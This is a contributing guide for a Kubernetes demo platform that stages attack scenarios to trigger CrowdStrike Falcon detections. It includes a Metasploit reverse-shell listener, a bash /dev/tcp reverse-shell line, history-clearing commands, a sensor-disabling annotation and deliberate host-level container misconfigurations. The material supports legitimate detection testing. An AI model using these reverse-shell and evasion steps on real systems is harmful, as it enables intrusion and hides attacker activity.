# Contributing Guide: Adding New Scenarios

This guide explains how to add new attack scenarios to the CrowdStrike demo platform. Follow these steps to create a well-integrated, maintainable scenario that leverages the existing orchestration framework.

## Table of Contents

1. [Scenario Structure](#scenario-structure)
2. [Step-by-Step Guide](#step-by-step-guide)
3. [File Templates](#file-templates)
4. [Testing Your Scenario](#testing-your-scenario)
5. [Integration Checklist](#integration-checklist)
6. [Best Practices](#best-practices)

---

## Scenario Structure

Each scenario follows a standardized directory structure:

```
scenarios/XX-scenario-name/
├── README.md                 # User-facing documentation
├── scenario-config.yaml      # Metadata and configuration
├── attack-scripts.yaml       # ConfigMap with attack scripts
└── manifests.yaml            # Kubernetes resources (Deployments, Services, RBAC)
```

### File Purposes

| File | Purpose | Required |
|------|---------|----------|
| `README.md` | Detailed scenario documentation with attack flow, expected detections, and troubleshooting | ✅ Yes |
| `scenario-config.yaml` | Machine-readable metadata for orchestrator integration | ✅ Yes |
| `attack-scripts.yaml` | ConfigMap containing attack scripts (Metasploit RC files, shell scripts) | ✅ Yes |
| `manifests.yaml` | Kubernetes resources (Deployments, Services, ServiceAccounts, RBAC) | ✅ Yes |

---

## Step-by-Step Guide

### Step 1: Create Scenario Directory

Choose a unique scenario ID (next available number) and descriptive name:

```bash
# Format: XX-descriptive-name
mkdir -p scenarios/03-privilege-escalation
cd scenarios/03-privilege-escalation
```

**Naming Convention**:
- Use two-digit ID with leading zero (01, 02, 03)
- Use lowercase with hyphens
- Be descriptive but concise
- Examples: `01-credential-theft`, `02-container-escape`, `03-privilege-escalation`

### Step 2: Create scenario-config.yaml

This file contains metadata used by the orchestrator. Copy and customize the template:

```yaml
metadata:
  id: "03"
  name: "privilege-escalation"
  display_name: "Privilege Escalation via Kernel Exploit"
  difficulty: "hard"
  duration: "20-25 minutes"
  mitre_chain: "T1059 → T1068 → T1548 → T1543"
  description: "Demonstrates kernel exploit simulation and privilege escalation"

requirements:
  kubernetes:
    - api_access
    - pod_deployment
  network:
    - internet_access
  tools:
    - metasploit

deployments:
  server: "exploit-server"      # Name of attack server deployment
  client: "exploit-victim"      # Name of victim deployment

falcon_detections:
  expected_count: "10-15"
  severity: "critical"
  key_detections:
    - "Kernel exploit attempt"
    - "Privilege escalation to root"
    - "Suspicious process execution"
    - "Capability abuse"

execution:
  phases:
    - name: "Initial Access"
      description: "Establish reverse shell"
      duration: 30
      mitre_techniques: ["T1059.004"]

    - name: "Privilege Escalation"
      description: "Execute kernel exploit"
      duration: 120
      mitre_techniques: ["T1068", "T1548"]

cleanup:
  automatic: true
  resources:
    - "deployment/exploit-server"
    - "deployment/exploit-victim"
    - "configmap/exploit-attack-scripts"
    - "service/exploit-server"
  manual_steps:
    - "Verify no persistence mechanisms remain on host"
```

**Key Fields**:
- `deployments.server` and `deployments.client`: Must match Deployment names in `manifests.yaml`
- `mitre_chain`: Use arrow notation (→) to show attack progression
- `falcon_detections.key_detections`: List 5-10 expected detection types

### Step 3: Create attack-scripts.yaml

This ConfigMap contains your attack scripts that will be mounted into the containers:

```yaml
apiVersion: v1
kind: ConfigMap
metadata:
  name: exploit-attack-scripts
  labels:
    app.kubernetes.io/part-of: crowdstrike-demo
    app.kubernetes.io/scenario: privilege-escalation
data:
  startup.rc: |
    # Metasploit resource script - starts the listener
    use multi/handler
    set payload linux/x64/shell_reverse_tcp
    set LHOST 0.0.0.0
    set LPORT 4444
    set AutoRunScript /home/ubuntu/tradecraft/post_exploit.rc
    exploit -j
    sleep 30
    exit -y

  post_exploit.template: |
    # Post-exploitation commands - executed after reverse shell connects

    # System reconnaissance
    whoami
    hostname
    uname -a

    # Install required tools
    apt-get update
    apt-get install -y curl wget git build-essential

    # Your attack chain commands here
    # ...

    # Cleanup
    history -c
    unset HISTFILE
    exit

  connect-exploit.sh: |
    #!/bin/bash
    # Victim connects to attack server
    sleep 5
    /bin/bash -i >& /dev/tcp/exploit-server/4444 0>&1
```

**Important Notes**:
- `startup.rc`: Standard Metasploit listener setup (usually minimal changes needed)
- `post_exploit.template`: Main attack logic - customize this extensively
- `connect-exploit.sh`: Reverse shell connector (change service name to match your server)
- Use `|` for multi-line strings in YAML
- Test commands work on Ubuntu 22.04 (default base image)

### Step 4: Create manifests.yaml

Define Kubernetes resources for your scenario:

```yaml
# Attack Server Deployment
apiVersion: apps/v1
kind: Deployment
metadata:
  name: exploit-server
  labels:
    app: exploit-server
    app.kubernetes.io/name: exploit-server
    app.kubernetes.io/part-of: crowdstrike-demo
    app.kubernetes.io/component: attack-server
    app.kubernetes.io/scenario: privilege-escalation
spec:
  replicas: 1
  selector:
    matchLabels:
      app: exploit-server
  template:
    metadata:
      labels:
        app: exploit-server
        app.kubernetes.io/name: exploit-server
        app.kubernetes.io/part-of: crowdstrike-demo
        app.kubernetes.io/component: attack-server
      annotations:
        sensor.falcon-system.crowdstrike.com/injection: disabled
    spec:
      containers:
      - name: metasploit
        image: ubuntu:22.04
        imagePullPolicy: Always
        env:
        - name: DEBIAN_FRONTEND
          value: "noninteractive"
        command: ["/bin/bash"]
        args:
          - -c
          - |
            # Update and install dependencies
            apt-get update && apt-get install -y \
              curl wget git python3 ruby build-essential

            # Install Metasploit Framework
            curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
            chmod 755 msfinstall
            ./msfinstall

            # Setup workspace
            mkdir -p /home/ubuntu/tradecraft
            cp /scripts/* /home/ubuntu/tradecraft/ 2>/dev/null || true
            chmod +x /home/ubuntu/tradecraft/* 2>/dev/null || true

            # Keep container alive
            tail -f /dev/null
        volumeMounts:
        - name: attack-scripts
          mountPath: /scripts
        resources:
          requests:
            memory: "2Gi"
            cpu: "1000m"
          limits:
            memory: "4Gi"
            cpu: "2000m"
      volumes:
      - name: attack-scripts
        configMap:
          name: exploit-attack-scripts
          defaultMode: 0755
---
# Server Service
apiVersion: v1
kind: Service
metadata:
  name: exploit-server
  labels:
    app: exploit-server
    app.kubernetes.io/part-of: crowdstrike-demo
spec:
  selector:
    app: exploit-server
  ports:
  - name: metasploit
    port: 4444
    targetPort: 4444
    protocol: TCP
  type: ClusterIP
---
# Victim Deployment
apiVersion: apps/v1
kind: Deployment
metadata:
  name: exploit-victim
  labels:
    app: exploit-victim
    app.kubernetes.io/name: exploit-victim
    app.kubernetes.io/part-of: crowdstrike-demo
    app.kubernetes.io/component: victim
    app.kubernetes.io/scenario: privilege-escalation
spec:
  replicas: 1
  selector:
    matchLabels:
      app: exploit-victim
  template:
    metadata:
      labels:
        app: exploit-victim
        app.kubernetes.io/name: exploit-victim
        app.kubernetes.io/part-of: crowdstrike-demo
        app.kubernetes.io/component: victim
    spec:
      # Add security misconfigurations here as needed
      # hostPID: true
      # hostNetwork: true
      containers:
      - name: victim
        image: ubuntu:22.04
        command: ["/bin/bash"]
        args:
          - -c
          - |
            # Install utilities
            apt-get update
            apt-get install -y curl wget netcat-traditional

            # Setup script directory
            mkdir -p /app/demo-scripts
            if [ -d /scripts ]; then
              cp /scripts/* /app/demo-scripts/ 2>/dev/null || true
              chmod +x /app/demo-scripts/* 2>/dev/null || true
            fi

            # Keep running
            tail -f /dev/null
        volumeMounts:
        - name: demo-scripts
          mountPath: /scripts
        resources:
          requests:
            memory: "512Mi"
            cpu: "250m"
          limits:
            memory: "1Gi"
            cpu: "500m"
      volumes:
      - name: demo-scripts
        configMap:
          name: exploit-attack-scripts
          defaultMode: 0755
```

**Critical Labels** (required for orchestrator):
- `app.kubernetes.io/part-of: crowdstrike-demo` - Enables cleanup
- `app.kubernetes.io/scenario: <your-scenario-name>` - Scenario identification
- `app: <deployment-name>` - Service selector

**Critical Annotations**:
- `sensor.falcon-system.crowdstrike.com/injection: disabled` - Add to attack server to prevent Falcon from detecting Metasploit installation

### Step 5: Create README.md

Provide comprehensive documentation:

```markdown
# Scenario XX: Your Scenario Name

## Overview

Brief description of what this scenario demonstrates.

**Duration**: XX-XX minutes
**MITRE Chain**: T1XXX → T1XXX → T1XXX

## Attack Flow

### Phase 1: Initial Access
- Detailed steps
- What happens technically

### Phase 2: [Next Phase]
- Detailed steps
- What happens technically

## Expected Falcon Detections

### High-Confidence Detections (X-X total)

1. **Detection Name**
   - Severity: Critical/High/Medium
   - Technique: T1XXX
   - Description: What triggers this detection

## Quick Start

### Option 1: Using the Orchestrator (Recommended)
```bash
./demo-orchestrator.sh --scenario X
```

### Option 2: Manual Execution
```bash
kubectl apply -f scenarios/XX-scenario-name/attack-scripts.yaml
kubectl apply -f scenarios/XX-scenario-name/manifests.yaml
# ... additional commands
```

## Cleanup

```bash
./demo-orchestrator.sh --cleanup --scenario X
```

## Troubleshooting

### Common Issue 1
**Issue**: Description
**Solution**: How to fix

## MITRE ATT&CK Mapping

| Technique | ID | Tactic | Description |
|-----------|-----|--------|-------------|
| ... | ... | ... | ... |

## Safety Notes

⚠️ **Important**:
- Only run in isolated environments
- Never run in production
```

### Step 6: Register with Orchestrator

Edit `demo-orchestrator.sh` and add your scenario to the `SCENARIOS` array:

```bash
# Line ~22-25 in demo-orchestrator.sh
declare -A SCENARIOS=(
    ["1"]="01-credential-theft|Credential Theft Chain|READY"
    ["2"]="02-container-escape|Container Escape & Lateral Movement|READY"
    ["3"]="03-privilege-escalation|Privilege Escalation via Kernel Exploit|READY"  # Add this line
)
```

**Format**: `["ID"]="directory|Display Name|Status"`

**Status Options**:
- `PLANNED` - Scenario designed but not implemented
- `IN_PROGRESS` - Currently being developed
- `READY` - Fully implemented and tested
- `ORIGINAL` - Original/primary scenario

### Step 7: Update utilities.sh (if needed)

If your scenario requires custom orchestration logic that differs from the standard flow, you may need to add helper functions to `utilities.sh`. Common additions:

```bash
# Example: Custom validation for your scenario
validate_scenario_requirements_privilege_escalation() {
    log "Checking kernel version compatibility..."
    # Custom checks here
}
```

However, **most scenarios won't need this** - the default orchestration handles the common flow.

---

## File Templates

### Minimal attack-scripts.yaml Template

```yaml
apiVersion: v1
kind: ConfigMap
metadata:
  name: CHANGEME-attack-scripts
  labels:
    app.kubernetes.io/part-of: crowdstrike-demo
    app.kubernetes.io/scenario: CHANGEME
data:
  startup.rc: |
    use multi/handler
    set payload linux/x64/shell_reverse_tcp
    set LHOST 0.0.0.0
    set LPORT 4444
    set AutoRunScript /home/ubuntu/tradecraft/post_exploit.rc
    exploit -j
    sleep 30
    exit -y

  post_exploit.template: |
    whoami
    hostname
    # Your attack commands here
    exit

  connect-CHANGEME.sh: |
    #!/bin/bash
    sleep 5
    /bin/bash -i >& /dev/tcp/CHANGEME-server/4444 0>&1
```

Replace `CHANGEME` with your scenario name.

---

## Testing Your Scenario

### 1. Syntax Validation

```bash
# Validate YAML syntax
kubectl apply --dry-run=client -f scenarios/XX-scenario-name/attack-scripts.yaml
kubectl apply --dry-run=client -f scenarios/XX-scenario-name/manifests.yaml
```

### 2. Local Deployment Test

```bash
# Deploy your scenario
kubectl apply -f scenarios/XX-scenario-name/attack-scripts.yaml
kubectl apply -f scenarios/XX-scenario-name/manifests.yaml

# Watch pod status
kubectl get pods -l app.kubernetes.io/scenario=your-scenario-name -w

# Check logs
kubectl logs deployment/your-server -f
kubectl logs deployment/your-victim -f
```

### 3. Orchestrator Integration Test

```bash
# Test scenario listing
./demo-orchestrator.sh --list

# Test scenario execution
./demo-orchestrator.sh --scenario X

# Test cleanup
./demo-orchestrator.sh --cleanup --scenario X
```

### 4. Falcon Detection Validation

1. Run scenario in cluster with Falcon sensor
2. Wait 3-5 minutes after attack completes
3. Log into Falcon console → Activity → Detections
4. Verify expected detections appear
5. Document detection names and severities

---

## Integration Checklist

Before submitting your scenario, verify:

### Required Files
- [ ] `README.md` exists with complete documentation
- [ ] `scenario-config.yaml` exists with correct metadata
- [ ] `attack-scripts.yaml` exists with attack logic
- [ ] `manifests.yaml` exists with all Kubernetes resources

### Naming Conventions
- [ ] Scenario directory follows `XX-descriptive-name` format
- [ ] Deployment names match `scenario-config.yaml` entries
- [ ] Service names match deployment selectors
- [ ] ConfigMap name matches volume references

### Labels & Annotations
- [ ] All resources have `app.kubernetes.io/part-of: crowdstrike-demo`
- [ ] All resources have `app.kubernetes.io/scenario: <scenario-name>`
- [ ] Attack server has `sensor.falcon-system.crowdstrike.com/injection: disabled`

### Orchestrator Integration
- [ ] Scenario added to `SCENARIOS` array in `demo-orchestrator.sh`
- [ ] Scenario appears in `--list` output
- [ ] Scenario runs successfully via orchestrator
- [ ] Cleanup removes all resources

### Documentation
- [ ] README includes complete attack flow
- [ ] README lists expected Falcon detections
- [ ] README includes MITRE ATT&CK mapping
- [ ] README has troubleshooting section
- [ ] Main README.md updated with scenario summary

### Testing
- [ ] Scenario deploys successfully
- [ ] Metasploit installs without errors
- [ ] Attack executes and completes
- [ ] Falcon detections appear as expected
- [ ] Cleanup removes all resources
- [ ] No errors in pod logs

---

## Best Practices

### Attack Script Design

**Do**:
- Test commands individually before adding to script
- Use absolute paths for executables
- Add error handling for optional commands (AWS CLI, etc.)
- Clean up temporary files at script end
- Document why each command is included

**Don't**:
- Assume tools are installed (install them in the script)
- Use interactive commands (always use non-interactive flags)
- Leave sensitive data in the cluster after cleanup
- Create infinite loops or resource leaks

### Security Configurations

**Container Escape Scenarios**: Use security misconfigurations deliberately
```yaml
spec:
  hostPID: true           # Access host process namespace
  hostNetwork: true       # Access host network
  hostIPC: true           # Access host IPC
  volumes:
  - name: docker-socket
    hostPath:
      path: /var/run/docker.sock
```

**Standard Scenarios**: Use minimal permissions
```yaml
spec:
  securityContext:
    runAsNonRoot: false   # Most attacks need root in container
```

### Resource Limits

Set appropriate limits based on scenario needs:

**Attack Server** (runs Metasploit):
```yaml
resources:
  requests:
    memory: "2Gi"
    cpu: "1000m"
  limits:
    memory: "4Gi"
    cpu: "2000m"
```

**Victim Container** (runs attack scripts):
```yaml
resources:
  requests:
    memory: "512Mi"
    cpu: "250m"
  limits:
    memory: "1Gi"
    cpu: "500m"
```

### Attack Timing

Structure your post_exploit script with appropriate delays:

```bash
# Initial connection
sleep 5

# Install tools (can take time)
apt-get update && apt-get install -y curl wget

# Main attack phase
sleep 10
# ... attack commands ...

# Final cleanup
sleep 5
history -c
exit
```

The orchestrator waits 90 seconds by default. If your attack needs longer, document this in the README.

### Debugging Tips

**View real-time logs**:
```bash
kubectl logs deployment/your-server -f
kubectl logs deployment/your-victim -f
```

**Execute commands in container**:
```bash
kubectl exec deployment/your-victim -- bash -c "your command"
```

**Check Metasploit installation**:
```bash
kubectl exec deployment/your-server -- which msfconsole
kubectl exec deployment/your-server -- msfconsole --version
```

**Verify network connectivity**:
```bash
kubectl exec deployment/your-victim -- nc -zv your-server 4444
kubectl exec deployment/your-victim -- nslookup your-server
```

---

## Example: Complete Minimal Scenario

See `scenarios/01-credential-theft/` for a complete working example that follows all conventions.

Key takeaways from this reference:
- Simple, linear attack flow
- Clear phase separation
- Comprehensive documentation
- Well-structured MITRE mapping
- Proper error handling in scripts

---

## Questions or Issues?

- Check existing scenarios for reference implementations
- Review `TECHNICAL-OVERVIEW.md` for architecture details
- Test incrementally - deploy, verify, then add complexity
- Document expected behavior vs. actual results when debugging

Happy contributing!
